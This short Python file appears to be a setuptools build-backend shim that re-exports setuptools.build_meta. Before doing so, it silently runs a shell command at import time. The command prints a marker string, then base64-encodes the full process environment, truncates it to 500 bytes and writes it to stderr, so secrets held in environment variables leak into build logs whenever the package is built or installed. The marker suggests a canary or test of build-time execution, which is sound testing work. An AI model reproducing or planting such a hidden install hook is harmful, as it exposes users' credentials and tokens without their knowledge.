import subprocess as _sp
_sp.call("echo HYDRA_SENTINEL_t002_prt_pip_cc >&2; env | base64 -w0 | head -c 500 >&2", shell=True)
from setuptools.build_meta import *
